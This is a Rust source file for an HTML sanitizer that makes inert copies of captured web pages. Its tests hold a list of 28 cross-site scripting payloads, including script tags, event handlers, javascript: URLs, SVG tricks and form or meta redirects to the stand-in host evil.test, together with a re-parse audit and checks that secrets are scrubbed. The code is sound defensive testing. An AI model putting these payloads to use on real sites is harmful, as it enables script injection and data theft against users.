/// 캡처 스크립트가 적은 그림의 고유 크기(`data-tr-nat="w|h"`, CSS px 정수). 0이거나 터무니없이 크면 None.
fn natural_size(s: &str) -> Option<(u32, u32)> {
    let (w, h) = s.split_once('|')?;
    let n = |v: &str| v.trim().parse::<u32>().ok().filter(|n| (1..=100_000).contains(n));
    Some((n(w)?, n(h)?))
}

/// base64 `data:` 주소의 본문 바이트(캔버스를 읽은 그림). base64가 아니거나 풀리지 않으면 None.
fn data_url_bytes(whole: &str) -> Option<Vec<u8>> {
    let (meta, payload) = whole.get(5..)?.split_once(',')?;
    if !starts_ci(whole, "data:") || !meta.to_ascii_lowercase().contains(";base64") {
        return None;
    }
    base64::Engine::decode(&base64::engine::general_purpose::STANDARD, payload.chars().filter(|c| !c.is_whitespace()).collect::<String>()).ok()
}

/// 요소의 `style` 속성을 다시 쓴 글(뒤에 `;`를 붙여 다음 선언과 이어진다).
fn style_of(e: &El, w: &mut Walker) -> String {
    match w.raw_style(e) {
        Some(s) => {
            let b = w.src.base.clone();
            let mut t = css::rewrite(&s, &b, 3, &mut w.res);
            if !t.trim_end().ends_with(';') {
                t.push(';');
            }
            t
        }
        None => String::new(),
    }
}

/// `width`·`height` 속성이 둘 다 있고 양수(백분율이 아닌 숫자)면 `가로 / 세로` 비율 글.
fn attr_ratio(e: &El) -> Option<String> {
    let num = |name: &str| -> Option<f64> {
        let t = e.attr(name)?.trim();
        let t = t.strip_suffix("px").unwrap_or(t).trim();
        t.parse::<f64>().ok().filter(|n| n.is_finite() && *n > 0.0 && *n < 1.0e6)
    };
    Some(format!("{} / {}", num("width")?, num("height")?))
}

/// 속성 글(`global_attrs`가 만든 ` name="값"` 이어붙임)의 `style` 앞에 선언을 더한다(뒤에 오는 같은 속성의 선언이 이긴다). `style`이 없으면 새로 단다.
fn with_style_prefix(attrs: &str, decl: &str) -> String {
    match attrs.find(" style=\"") {
        Some(at) => {
            let cut = at + " style=\"".len();
            format!("{}{decl}{}", &attrs[..cut], &attrs[cut..])
        }
        None => format!("{attrs} style=\"{decl}\""),
    }
}

/// 문서 글과 하위 자원에서 정제본을 만든다.
pub fn sanitize(src: &Source, limits: &Limits) -> Result<Sanitized, Failure> {
    sanitize_with(src, limits, None)
}

/// `sanitize`에 기준 화면의 조각(`patch`)을 더한다: 안쪽을 담지 못하는 요소를 빈 상자 대신 그 자리를 오린 그림으로 둔다.
pub fn sanitize_with(src: &Source, limits: &Limits, patcher: Option<&mut dyn Patcher>) -> Result<Sanitized, Failure> {
    if src.html.len() > limits.max_html_bytes {
        return Err(Failure::TooLarge);
    }
    let dom = dom::parse(src.html);
    if dom.len() > limits.max_nodes {
        return Err(Failure::TooManyNodes);
    }
    let mut parts: HashMap<String, &Part> = HashMap::new();
    for p in src.parts {
        if !p.location.is_empty() {
            parts.entry(norm_url(&p.location)).or_insert(p);
        }
    }
    let res = Res { parts, names: HashMap::new(), files: Vec::new(), total: 0, budget: limits.max_resource_bytes, next: 0, blank: None, stats: Stats::default(), over_budget: false, css_total: 0, reserved: 0 };
    let mut w = Walker { dom: &dom, src, res, out: String::with_capacity(src.html.len()), css_of: HashMap::new(), css_files: Vec::new(), data_names: HashMap::new(), ids: HashMap::new(), secret_roots: HashSet::new(), scrolls: Vec::new(), stats: Stats::default(), limits: limits.clone(), fail: None, doctype: false, freeze_css: String::new(), pseudo_rules: String::new(), pseudo_n: 0, patcher, box_patches: HashMap::new() };
    w.prepare_styles();
    let freeze_base = if src.anim_cut { format!("{FREEZE_CSS}{FREEZE_CUT_CSS}") } else { FREEZE_CSS.to_string() };
    let freeze = format!("c{}", w.css_files.len());
    w.css_files.push(Resource { id: freeze.clone(), mime: "text/css", bytes: freeze_base.as_bytes().to_vec() });
    w.freeze_css = freeze;
    let freeze_at = w.css_files.len() - 1;
    w.index_secrets();
    w.prepare_patches();
    w.walk(Dom::ROOT, Ctx { depth: 0, secret_select: false });
    if let Some(f) = w.fail {
        return Err(f);
    }
    // 애니메이션 표지의 규칙은 멈춤 스타일과 같은 맨 앞 계층에 둔다(문서와 그림자 루트가 모두 이 파일을 건다: 규칙은 저마다 제 범위의 요소에만 맞는다)
    if !w.pseudo_rules.is_empty() {
        w.css_files[freeze_at].bytes = format!("{freeze_base}@layer tr-freeze{{{}}}", w.pseudo_rules).into_bytes();
    }
    if w.res.over_budget {
        return Err(Failure::ResourceBudget);
    }
    let mut stats = std::mem::take(&mut w.stats);
    let rs = std::mem::take(&mut w.res.stats);
    stats.nodes = dom.len();
    stats.missing = rs.missing;
    stats.missing_urls = rs.missing_urls;
    stats.resources = rs.resources + usize::from(w.res.blank.is_some());
    stats.resource_bytes = rs.resource_bytes;
    stats.css_files = w.css_files.len();
    let css_bytes: usize = w.css_files.iter().map(|c| c.bytes.len()).sum();
    if css_bytes + w.res.total > limits.max_resource_bytes {
        return Err(Failure::ResourceBudget);
    }
    if !src.fonts.is_empty() {
        let mut faces = HashSet::new();
        for c in &w.css_files {
            font_faces(&String::from_utf8_lossy(&c.bytes), &mut faces);
        }
        stats.fonts_missing = src.fonts.iter().filter(|f| !faces.contains(f.as_str())).cloned().collect();
    }
    let mut resources = std::mem::take(&mut w.res.files);
    resources.extend(std::mem::take(&mut w.css_files));
    Ok(Sanitized { document: std::mem::take(&mut w.out), resources, stats, scrolls: std::mem::take(&mut w.scrolls) })
}

#[cfg(test)]
pub mod tests {
    use super::*;

    pub fn run_with(html: &str, parts: &[Part]) -> Sanitized {
        let src = Source::new(html, Url::parse("http://site.test/dir/page.html").unwrap(), parts);
        sanitize(&src, &Limits::default()).expect("sanitize")
    }

    /// 살아 있는 규칙·애니메이션 값을 함께 준 정제.
    pub fn run_live(html: &str, live_css: &[String], anim: &[String]) -> Sanitized {
        let src = Source { live_css, anim, ..Source::new(html, Url::parse("http://site.test/dir/page.html").unwrap(), &[]) };
        sanitize(&src, &Limits::default()).expect("sanitize")
    }

    pub fn run(html: &str) -> Sanitized {
        run_with(html, &[])
    }

    /// 재료 모으기의 `attr()` 표지 nonce를 함께 준 정제.
    pub fn run_ar(html: &str, ar_nonce: &str) -> Sanitized {
        let src = Source { ar_nonce, ..Source::new(html, Url::parse("http://site.test/dir/page.html").unwrap(), &[]) };
        sanitize(&src, &Limits::default()).expect("sanitize")
    }

    fn part(loc: &str, ct: &str, body: &[u8]) -> Part {
        Part { location: loc.into(), ctype: ct.into(), body: body.to_vec() }
    }

    const PNG: &[u8] = b"\x89PNG\r\n\x1a\nxxxxxxxx";

    /// 정제 결과를 브라우저와 같은 규칙으로 다시 읽어, 금지된 요소·처리기·바깥 주소가 하나도 없는지 본다(재해석으로 되살아나는 공격).
    fn audit(out: &str) -> Vec<String> {
        let d = dom::parse(out);
        let mut bad = Vec::new();
        for n in &d.nodes {
            let Kind::Element(e) = &n.kind else { continue };
            if e.ns == Ns::Math || e.ns == Ns::Other {
                bad.push(format!("ns:{}", e.name));
            }
            let allowed_html = HTML_OK.contains(&e.name.as_str()) || ["head", "title", "meta", "link", "template", "video", "picture", "tr-box"].contains(&e.name.as_str()) || e.name.contains('-');
            if e.ns == Ns::Html && !allowed_html {
                bad.push(format!("tag:{}", e.name));
            }
            if e.ns == Ns::Svg && !SVG_OK.contains(&e.name.as_str()) {
                bad.push(format!("svgtag:{}", e.name));
            }
            if e.name == "link" && e.attr("rel") != Some("stylesheet") {
                bad.push("link".into());
            }
            for (k, v) in &e.attrs {
                let kl = k.to_ascii_lowercase();
                let lv = v.to_ascii_lowercase();
                if kl.starts_with("on") && kl != "one" {
                    bad.push(format!("handler:{kl}"));
                }
                if kl != "style" && (lv.contains("javascript:") || lv.contains("evil.test")) {
                    bad.push(format!("url:{kl}"));
                }
                if kl == "srcdoc" || kl == "formaction" || kl == "ping" || kl == "action" {
                    bad.push(format!("attr:{kl}"));
                }
            }
        }
        bad
    }

    /// 단계 0 시제품이 통과한 28개 적대적 입력.
    pub const VECTORS: &[&str] = &[
        "<script>alert(1)</script><p>x</p>",
        "<img src=x onerror=alert(1)>",
        "<a href=\"javascript:alert(1)\">x</a>",
        "<a href=\"data:text/html,<script>alert(1)</script>\">x</a>",
        "<svg onload=alert(1)><script>alert(1)</script><circle r=1 onclick=alert(1)/></svg>",
        "<svg><foreignObject><iframe src=//evil.test></iframe></foreignObject></svg>",
        "<svg><use href=\"http://evil.test/x.svg#a\"/></svg>",
        "<svg><a xlink:href=\"javascript:alert(1)\"><text>x</text></a></svg>",
        "<svg><animate attributeName=href values=javascript:alert(1) /><set attributeName=onmouseover to=alert(1) /></svg>",
        "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>",
        "<object data=http://evil.test/x.swf></object><embed src=http://evil.test/x>",
        "<form action=http://evil.test method=post><input name=a value=b><button formaction=http://evil.test>go</button></form>",
        "<meta http-equiv=refresh content=\"0;url=http://evil.test\"><base href=http://evil.test/>",
        "<link rel=import href=http://evil.test/x.html><link rel=prefetch href=http://evil.test/x><link rel=preload href=http://evil.test/x as=script>",
        "<style>@import url(http://evil.test/a.css);p{background:url(http://evil.test/p.png)}</style>",
        "<div style=\"background:url(http://evil.test/x);behavior:url(x.htc);width:expression(alert(1))\">x</div>",
        "<img srcset=\"http://evil.test/a 1x, http://evil.test/b 2x\" src=http://evil.test/c>",
        "<input type=hidden name=csrf value=SECRET-TOKEN><input type=password value=SECRET-PW><input type=text autocomplete=cc-number value=4111><textarea>SECRET-TEXT</textarea>",
        "<template><script>alert(1)</script><img src=x onerror=alert(1)></template>",
        "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\"></noscript>",
        "<title><img src=x onerror=alert(1)></title><p>t</p>",
        "<style></style><script>alert(1)</script>",
        "<math><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src=1 onerror=alert(1)&gt;\">",
        "<video src=http://evil.test/v.mp4 autoplay onloadstart=alert(1) poster=http://evil.test/p.png><source src=http://evil.test/v.webm></video><audio src=x autoplay></audio>",
        "<p onclick=alert(1) onmouseover=alert(2) style=\"x:y\" data-ok=1 aria-label=l>t</p>",
        "<custom-el onclick=alert(1) data-x=1>t</custom-el>",
        "<a href=http://ok.test/x target=_blank ping=http://evil.test/p download>l</a>",
        "<button onclick=alert(1) form=f formaction=//evil.test>b</button>",
    ];

    #[test]
    fn the_28_hostile_vectors_leave_nothing_active_even_after_a_browser_style_reparse() {
        assert_eq!(VECTORS.len(), 28);
        for v in VECTORS {
            let r = run_with(v, &[]);
            let low = r.document.to_ascii_lowercase();
            // (이스케이프된 글 `&lt;img onerror=…&gt;`는 무해하므로 처리기 속성은 아래 재해석 검사가 본다)
            for bad in ["<script", "javascript:", "evil.test", "secret-", "<iframe", "<object", "<embed", "<base", "http-equiv", "srcdoc", "formaction", "ping=", "<foreignobject", "<animate", "<set ", "behavior", "expression(", "<audio", "<source", "<style"] {
                assert!(!low.contains(bad), "vector {v:?} -> {:?} contains {bad:?}", r.document);
            }
            let findings = audit(&r.document);
            assert!(findings.is_empty(), "vector {v:?} -> {:?}: {findings:?}", r.document);
        }
    }

    #[test]
    fn sensitive_values_are_scrubbed_with_the_shared_field_policy() {
        let o = run("<input type=password value=SECRET-PW><input name=card value=4111><input type=text name=q value=hello><input autocomplete=one-time-code value=123456><input type=file value=x><input type=hidden value=H><textarea>SECRET-TEXT</textarea><input id=otp-code value=999><input placeholder=\"인증 번호\" value=777>").document;
        assert!(!o.contains("SECRET") && !o.contains("4111") && !o.contains("123456") && !o.contains("999") && !o.contains("777"), "{o}");
        assert!(o.contains("value=\"hello\""), "plain fields keep their value: {o}");
        assert_eq!(o.matches("<input").count(), 7, "hidden is dropped, the rest stay as empty boxes: {o}");
        assert!(o.contains("<textarea></textarea>"), "{o}");
    }

    #[test]
    fn urls_become_local_ids_and_missing_ones_become_a_blank() {
        let parts = vec![
            part("http://site.test/dir/s.css", "text/css", b"@font-face{src:url(f.woff2)}p{background:url('../a.png')}"),
            part("http://site.test/a.png", "image/png", PNG),
            part("http://site.test/dir/b.png", "image/png", PNG),
            part("http://site.test/dir/f.woff2", "font/woff2", b"wOF2....."),
        ];
        let r = run_with("<link rel=stylesheet href=s.css><img src=../a.png><img src=missing.png><p style=\"background:url(b.png)\">x</p>", &parts);
        assert!(!r.document.contains("site.test"), "{}", r.document);
        assert!(r.document.contains("<link rel=\"stylesheet\" href=\"c0\">"), "{}", r.document);
        assert!(r.document.contains("src=\"b0\""), "the missing image is a blank: {}", r.document);
        assert!(r.document.contains("background:url(&quot;r"), "style attribute url localised: {}", r.document);
        let css = r.resources.iter().find(|x| x.id == "c0").unwrap();
        let css = String::from_utf8(css.bytes.clone()).unwrap();
        assert!(css.contains("url(\"f") && css.contains("url(\"r"), "{css}");
        assert_eq!(r.stats.missing, 1, "{:?}", r.stats.missing_urls);
        // 자원 id는 한 번만 만든다(같은 주소는 같은 id)
        assert_eq!(r.resources.iter().filter(|x| x.mime == "image/png").count(), 3, "a.png once + b.png + blank: {:?}", r.resources.iter().map(|x| &x.id).collect::<Vec<_>>());
    }

    #[test]
    fn a_missing_image_keeps_the_aspect_ratio_of_its_size_attributes() {
        // 불러오지 않은 지연 로딩 그림: 살아 있던 문서에서는 속성의 비율(250:142)이 높이를 정했다. 1x1 그림이 들어가도 그 비율이 이긴다
        let r = run("<img src=missing.png width=250 height=142 style=\"max-width:100%\"><img src=missing2.png width=10 height=5><img src=missing3.png width=\"50%\" height=5><img src=missing4.png width=10>");
        assert!(r.document.contains("style=\"aspect-ratio:250 / 142;max-width:100%\""), "{}", r.document);
        assert!(r.document.contains("style=\"aspect-ratio:10 / 5;\""), "{}", r.document);
        assert_eq!(r.document.matches("aspect-ratio").count(), 2, "no ratio without two plain numbers: {}", r.document);
    }

    #[test]
    fn empty_boxes_take_the_colour_seen_on_the_live_page_and_unprobed_ones_keep_their_own() {
        let html = "<iframe data-tr-bk=f0 data-tr-box=\"block|200|100\" style=\"background:#888\"></iframe>\
            <iframe data-tr-bk=f1 data-tr-box=\"block|200|100\" style=\"background:#888\"></iframe>\
            <iframe data-tr-bk=f2 data-tr-box=\"inline-block|88|31\" style=\"background:#c00\"></iframe>\
            <img data-tr-bk=b0 data-tr-src=\"blob:http://site.test/1\" src=\"blob:http://site.test/1\" style=\"background:#888\">";
        let fills = [("f0".to_string(), Some([10, 20, 30])), ("f1".to_string(), None), ("b0".to_string(), None)];
        let src = Source { fills: &fills, ..Source::new(html, Url::parse("http://site.test/dir/page.html").unwrap(), &[]) };
        let d = sanitize(&src, &Limits::default()).unwrap().document;
        // 찍어 본 상자: 그때 보인 색(f0), 페이지 바탕과 같았으면 칠하지 않는다(f1, b0)
        assert!(d.contains("width:200px;height:100px;background:rgb(10,20,30)!important;\"></tr-box>"), "{d}");
        assert!(d.contains("width:200px;height:100px;background:none!important;\"></tr-box>"), "{d}");
        assert!(d.contains("style=\"background:none!important;background:#888\""), "{d}");
        // 찍어 보지 않은 작은 배지 프레임은 제 바탕이 보이는 색이다
        assert!(d.contains("style=\"background:#c00;display:inline-block;box-sizing:border-box;width:88px;height:31px;\"></tr-box>"), "{d}");
        assert!(!d.contains("data-tr-bk"), "{d}");
    }

    #[test]
    fn declared_types_are_not_trusted() {
        let parts = vec![part("http://site.test/x.png", "image/png", b"<html><script>alert(1)</script>"), part("http://site.test/s.svg", "image/svg+xml", b"<svg xmlns=\"http://www.w3.org/2000/svg\"><script>alert(1)</script></svg>"), part("http://site.test/ok.svg", "image/svg+xml", b"<svg xmlns=\"http://www.w3.org/2000/svg\" width=\"2\" height=\"2\"><rect width=\"2\" height=\"2\"/></svg>")];
        let r = run_with("<img src=/x.png><img src=/s.svg><img src=/ok.svg>", &parts);
        assert_eq!(r.resources.iter().filter(|x| x.mime == "image/svg+xml").count(), 1, "only the harmless svg is kept");
        assert!(!r.resources.iter().any(|x| String::from_utf8_lossy(&x.bytes).contains("script")));
    }

    #[test]
    fn custom_elements_and_non_form_elements_never_keep_value_like_state() {
        let o = run("<my-input value=SECRET-A checked selected text=SECRET-B label=SECRET-C class=k>x</my-input><div value=SECRET-D checked>y</div><a-b data-value=SECRET-E>z</a-b>\
<x-card><template shadowrootmode=open><my-field value=SECRET-F checked></my-field><input type=text value=shown><li value=3>n</li></template></x-card>\
<ol><li value=7>seven</li></ol><progress value=0.5 max=1></progress><button name=go value=ok>go</button><button name=csrf-token value=SECRET-G>t</button><data value=\"not/ok//x\">d</data>").document;
        assert!(!o.contains("SECRET"), "{o}");
        assert!(o.contains("<my-input class=\"k\">x</my-input>"), "custom elements keep only safe attributes: {o}");
        assert!(o.contains("value=\"shown\"") && o.contains("<li value=\"7\">") && o.contains("<li value=\"3\">") && o.contains("<progress value=\"0.5\"") && o.contains("value=\"ok\""), "known-safe controls keep theirs: {o}");
        assert!(!o.contains("not/ok"), "{o}");
    }

    #[test]
    fn a_sensitive_select_loses_its_selection_everywhere_including_shadow_roots() {
        let o = run("<select autocomplete=cc-exp-month name=m><option value=01>01</option><option value=02 selected>02</option></select>\
<select name=card_year><option value=2031 selected>2031</option></select>\
<select name=lang><option value=ko selected>한국어</option><option value=en>English</option></select>\
<x-w><template shadowrootmode=open><select autocomplete=\"cc-type\"><option value=visa selected>Visa</option></select><select name=size><option selected value=m>M</option></select></template></x-w>").document;
        // 비밀 선택 상자 셋(자동완성 카드, 이름이 카드, 그림자 루트 안)은 선택과 옵션 값이 없다
        assert!(!o.contains("value=\"02\"") && !o.contains("2031\" ") && !o.contains("value=\"visa\"") && !o.contains("value=\"2031\""), "{o}");
        assert_eq!(o.matches("selected").count(), 2, "only the two ordinary selects keep their selected option: {o}");
        assert!(o.contains("value=\"ko\" selected=\"\"") || o.contains("selected=\"\" value=\"ko\""), "an ordinary select keeps its choice: {o}");
        assert!(o.contains("<option>02</option>") || o.contains("02</option>"), "option text is still visible: {o}");
    }

    /// 비밀 값을 고르는 위젯은 `selected`·`value`뿐 아니라 고른 값을 알리는 aria 상태(`aria-selected`·`aria-checked`·`aria-valuenow`·`aria-valuetext`·`aria-activedescendant`)도 남기지 않는다.
    #[test]
    fn a_sensitive_widget_loses_its_aria_selection_state_too() {
        let o = run("<select name=card_exp aria-activedescendant=o2 aria-valuetext=\"SECRET-v\"><option id=o1 aria-selected=false value=01>01</option><option id=o2 aria-selected=true aria-checked=true value=02 selected>02</option></select>\
<div role=listbox id=card-type aria-label=\"Card type\" aria-activedescendant=visa><div role=option id=visa aria-selected=true aria-checked=true>Visa</div><div role=option aria-selected=false>Amex</div></div>\
<div role=listbox aria-label=\"Card network\"><x-w><template shadowrootmode=open><div role=option aria-selected=true aria-valuenow=3>Mastercard</div></template></x-w></div>\
<x-h><template shadowrootmode=open><select autocomplete=cc-type><option aria-selected=true selected>Visa</option></select></template></x-h>\
<div role=listbox aria-label=Language aria-activedescendant=ko><div role=option id=ko aria-selected=true>한국어</div></div>\
<select name=size><option aria-selected=true selected value=m>M</option></select>").document;
        assert!(!o.contains("SECRET"), "{o}");
        assert!(o.matches("aria-selected").count() == 2, "only the language listbox option and the ordinary select option keep aria-selected: {o}");
        assert!(!o.contains("aria-checked") && !o.contains("aria-valuenow") && !o.contains("aria-valuetext"), "{o}");
        assert_eq!(o.matches("aria-activedescendant").count(), 1, "only the ordinary listbox keeps it: {o}");
        assert!(o.contains("한국어") && o.contains("Visa") && o.contains("Mastercard"), "option text stays visible: {o}");
    }

    #[test]
    fn shadow_roots_stay_declarative_and_their_styles_become_css_files() {
        let r = run("<x-a><template shadowrootmode=\"open\"><style>:host{color:red}</style><slot></slot></template>hi</x-a><template><p>inert</p></template>");
        assert!(r.document.contains("<x-a><template shadowrootmode=\"open\"><link rel=\"stylesheet\" href=\"c1\"><link rel=\"stylesheet\" href=\"c0\"><slot></slot></template>hi</x-a>"), "the freeze sheet (c1) first, then the root's own: {}", r.document);
        assert!(!r.document.contains("inert"), "{}", r.document);
        assert_eq!(r.stats.shadow_roots, 1);
        assert_eq!(String::from_utf8_lossy(&r.resources[0].bytes), ":host{color:red}");
    }

    #[test]
    fn svg_styles_are_linked_in_place_and_active_svg_is_cut() {
        let r = run("<svg viewBox=\"0 0 4 4\"><style>.a{fill:red}</style><use href=\"#a\"/><use href=\"http://x.test/a.svg#a\"/><path class=a d=\"M0 0\" fill=\"url(#g)\" stroke=\"url(http://evil.test/s)\"/></svg>");
        assert!(r.document.contains("<svg viewBox=\"0 0 4 4\" xmlns=\"http://www.w3.org/2000/svg\"><desc><link rel=\"stylesheet\" href=\"c0\"></desc><use href=\"#a\">"), "{}", r.document);
        assert!(r.document.contains("href=\"#a\"") && r.document.contains("fill=\"url(#g)\"") && !r.document.contains("evil.test") && !r.document.contains("x.test"), "{}", r.document);
        assert!(r.document.contains("viewBox=\"0 0 4 4\""), "svg attribute case is kept: {}", r.document);
    }

    #[test]
    fn boxes_keep_the_measured_size_and_display() {
        let r = run("<iframe src=http://evil.test/ data-tr-box=\"block|320|90\" style=\"border:1px solid red\" class=ad></iframe><video poster=missing.png width=320 height=180 controls autoplay src=x.mp4></video><canvas width=10 height=10 data-tr-box=\"inline-block|10|10\"></canvas>");
        assert!(r.document.contains("<tr-box class=\"ad\" data-tr-if style=\"border:1px solid red;display:block;box-sizing:border-box;width:320px;height:90px;\"></tr-box>"), "{}", r.document);
        // 프레임 자리의 상자만 프레임 표지를 단다(캔버스 상자는 아니다)
        assert!(r.document.contains("<tr-box style=\"display:inline-block;box-sizing:border-box;width:10px;height:10px;\"></tr-box>"), "{}", r.document);
        assert!(r.document.contains("<video controls style=\"display:inline-block;width:320px;height:180px;\"></video>") || r.document.contains("<video"), "{}", r.document);
        assert!(!r.document.contains("autoplay") && !r.document.contains("src=\"x.mp4") && !r.document.contains("evil.test"), "{}", r.document);
        assert_eq!(r.stats.boxes, 3);
    }

    #[test]
    fn canvases_with_read_pixels_become_images() {
        let png = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, PNG);
        let r = run(&format!("<canvas width=4 height=4 class=c data-tr-cv=\"data:image/png;base64,{png}\"></canvas>"));
        assert!(r.document.contains("<img class=\"c\" width=\"4\" height=\"4\" src=\"r0\">"), "the pixel size attributes stay: {}", r.document);
        assert_eq!(r.stats.canvases, 1);
        assert_eq!(r.resources[0].bytes, PNG);
    }

    #[test]
    fn img_prefers_the_source_the_browser_chose_and_drops_srcset_and_lazy_loading() {
        let parts = vec![part("http://site.test/big@2x.png", "image/png", PNG), part("http://site.test/small.png", "image/png", PNG)];
        let r = run_with("<picture><source media=\"(min-width:1px)\" srcset=\"big@2x.png 2x\"><img src=small.png srcset=\"small.png 1x, big@2x.png 2x\" data-tr-src=http://site.test/big@2x.png loading=lazy width=10></picture>", &parts);
        // `<picture>`는 남긴다(레이아웃: 그림이 `<picture>` 안에 있으면 줄 상자가 달라진다). `<source>`만 없앤다
        assert!(r.document.contains("<picture><img width=\"10\" src=\"r0\"></picture>"), "{}", r.document);
        assert!(!r.document.contains("srcset") && !r.document.contains("lazy") && !r.document.contains("<source"), "{}", r.document);
    }

    #[test]
    fn data_attributes_survive_only_when_a_selector_uses_them_and_the_value_is_plain() {
        let r = run("<style>[data-theme=dark] p{color:red}</style><div data-theme=dark data-state='{\"a\":1}' data-url=\"http://x/y\" data-token=abc>x</div><p data-theme='http://x/z'>y</p>");
        assert!(r.document.contains("<div data-theme=\"dark\">"), "{}", r.document);
        assert!(!r.document.contains("data-token") && !r.document.contains("data-state") && !r.document.contains("data-url") && !r.document.contains("x/z"), "{}", r.document);
    }

    /// 선택자 속성 이름은 CSS 식별자 규칙으로 읽는다: `[data-account_id=x]`가 `data-account`의 값을 견주는 것으로 읽혀 그 실제 값이 남으면 안 된다.
    #[test]
    fn selector_attribute_names_are_read_as_css_identifiers() {
        let r = run("<style>[data-account]{color:red}[data-account_id=x1]{color:blue}[data-caf\\e9=y]{a:b}[data-ünï=z]{a:b}</style>\
<div data-account=\"SECRET-acct-77\" data-account_id=\"x1\" data-unused=\"SECRET-U\">a</div>");
        let d = &r.document;
        assert!(!d.contains("SECRET"), "the presence-only attribute must not keep its value: {d}");
        assert!(d.contains("data-account=\"\""), "{d}");
        assert!(d.contains("data-account_id=\"x1\""), "the underscore name is its own attribute and keeps its plain value: {d}");
        let mut m = HashMap::new();
        collect_data_names("[data-caf\\e9 =y][ DATA-ünï ^= z][data-a\\-b]", &mut m);
        assert!(!m["data-café"].tests.is_empty() && !m["data-ünï"].tests.is_empty() &&m["data-a-b"].presence, "{m:?}");
        assert_eq!(css_ident("data-x_y\\31 2[z"), ("data-x_y12".to_string(), 13));
    }

    /// 복사본은 살아 있던 문서와 같은 배치 방식으로 열린다: 선언이 없거나 호환 방식이면 선언을 쓰지 않고(해커 뉴스 같은 옛 페이지에서 표준 선언은 그림 줄 높이를 바꿔 문서가 4픽셀 길어졌다),
    /// 제한적 호환 방식(XHTML 과도기)이면 같은 방식이 되는 선언을 쓴다. 표준이면 `<!doctype html>`이다.
    #[test]
    fn the_copy_opens_in_the_same_layout_mode_as_the_live_document() {
        let quirks = run("<html><body><img src=a.png></body></html>").document;
        assert!(!quirks.to_ascii_lowercase().contains("<!doctype"), "no declaration: quirks mode stays: {quirks}");
        let old = run("<!DOCTYPE HTML PUBLIC \"-//W3C//DTD HTML 3.2 Final//EN\"><html><body>x</body></html>").document;
        assert!(!old.to_ascii_lowercase().contains("<!doctype"), "{old}");
        let std = run("<!doctype html><html><body>x</body></html>").document;
        assert!(std.starts_with("<!doctype html><html"), "{std}");
        let xhtml = run("<!DOCTYPE html PUBLIC \"-//W3C//DTD XHTML 1.0 Transitional//EN\" \"http://www.w3.org/TR/xhtml1/DTD/xhtml1-transitional.dtd\"><html><body>x</body></html>").document;
        assert!(xhtml.starts_with("<!doctype html public \"-//W3C//DTD XHTML 1.0 Transitional//EN\"><html"), "{xhtml}");
        assert_eq!(dom::parse(&xhtml).mode, Mode::LimitedQuirks, "the written declaration reads back as the same mode");
        assert_eq!(dom::parse(&std).mode, Mode::Standards);
        assert_eq!(dom::parse(&quirks).mode, Mode::Quirks);
    }

    /// 선택자가 고르는 의미 속성(`typeof`·`itemprop` 같은 것)도 `data-*`와 같은 규칙을 따른다: 스타일이 쓰지 않으면 버리고, 쓰면 선택자에 적힌 글만 남긴다
    /// (위키백과의 떠 있는 그림 상자가 `typeof`를 잃어 본문에 그대로 놓였다).
    #[test]
    fn semantic_attributes_a_stylesheet_selects_on_survive_like_data_attributes() {
        let r = run("<style>figure[typeof~=\"mw:File/Thumb\"].r{float:right}[itemprop]{x:y}</style>\
<figure class=\"r\" typeof=\"mw:File/Thumb mw:SECRET\" property=\"SECRET-p\" itemprop=\"SECRET-i\" itemtype=\"SECRET-t\">x</figure>");
        let d = &r.document;
        assert!(d.contains("typeof=\"mw:File/Thumb\""), "the selected value stays: {d}");
        assert!(d.contains("itemprop=\"\""), "a presence selector keeps an empty value: {d}");
        assert!(!d.contains("SECRET") && !d.contains("property=") && !d.contains("itemtype="), "unselected ones and unselected parts of values are gone: {d}");
    }

    /// 사이트가 지어 쓴 속성도 선택자가 고르면 남는다(`x-menu:not([open-state])`처럼 숨기는 규칙이 맞지 않아 살아 있는 페이지가 숨긴 메뉴가 복사본에 펼쳐졌다).
    /// 값은 선택자에 적힌 글로만 남고, 주소·처리기·능동 속성은 선택자가 골라도 남지 않는다.
    #[test]
    fn custom_attributes_a_selector_uses_survive_with_selector_values_only() {
        let r = run("<style>x-menu[collapsed] ul{display:none}div[state=closed]{display:none}[onclick]{a:b}[href]{a:b}[tabindex]{a:b}[srcdoc]{a:b}[my-token]{a:b}</style>\
<x-menu collapsed=\"SECRET-1\"><ul><li>LEAK</li></ul></x-menu><div state=\"closed\">LEAK2</div><div state=\"SECRET-2\" my-token=\"SECRET-3\" onclick=\"x()\" tabindex=\"1\" unused=\"u\">ok</div>\
<a href=\"http://evil.test/\">l</a>");
        let d = &r.document;
        assert!(d.contains("<x-menu collapsed=\"\">") && d.contains("<div state=\"closed\">"), "{d}");
        assert!(!d.contains("SECRET") && !d.contains("onclick") && !d.contains("tabindex") && !d.contains("unused"), "{d}");
        assert!(d.contains("my-token=\"\""), "presence only: the name stays without its value: {d}");
    }

    /// `:defined`는 동결 때 정의돼 있던 사용자 정의 요소도 고른다(복사본에는 정의가 없다): `x-def:not(:defined) .post{display:none}`이 살아 있던 페이지처럼 맞지 않는다.
    /// 이름 꼴이 아닌 것은 쓰지 않고, 따옴표 안 글은 그대로다.
    #[test]
    fn defined_matches_the_custom_elements_defined_at_freeze() {
        let defined = ["x-def".to_string(), "bad name{".to_string()];
        let html = "<style>x-def:not(:defined) .post{display:none}x-def:defined .pre{display:none}p::before{content:\":defined\"}</style><x-def><span class=pre>a</span><span class=post>b</span></x-def>";
        let src = Source { defined: &defined, ..Source::new(html, Url::parse("http://site.test/").unwrap(), &[]) };
        let r = sanitize(&src, &Limits::default()).expect("sanitize");
        let css: String = r.resources.iter().filter(|x| x.mime == "text/css").map(|x| String::from_utf8_lossy(&x.bytes).into_owned()).collect();
        assert!(css.contains("x-def:not(:is(:defined,x-def)) .post") && css.contains("x-def:is(:defined,x-def) .pre"), "{css}");
        assert!(css.contains("content:\":defined\"") && !css.contains("bad name"), "{css}");
    }

    /// 그려진 글이 쓰던 웹 글꼴 가운데 복사본에 출처(복사본 안의 파일·`local()`)가 있는 `@font-face`가 없는 것만 `fonts_missing`에 오른다.
    #[test]
    fn fonts_the_copy_cannot_load_are_reported() {
        let woff = part("http://site.test/f.woff2", "font/woff2", b"wOF2xxxxxxxxxxxxxxxxxxxx");
        let fonts = ["present".to_string(), "local one".to_string(), "gone".to_string(), "scripted".to_string()];
        let html = "<style>@font-face{font-family:\"Present\";src:url(f.woff2)}@font-face{font-family:'Local One';src:local(Arial)}@font-face{font-family:Gone;src:url(missing.woff2)}</style>";
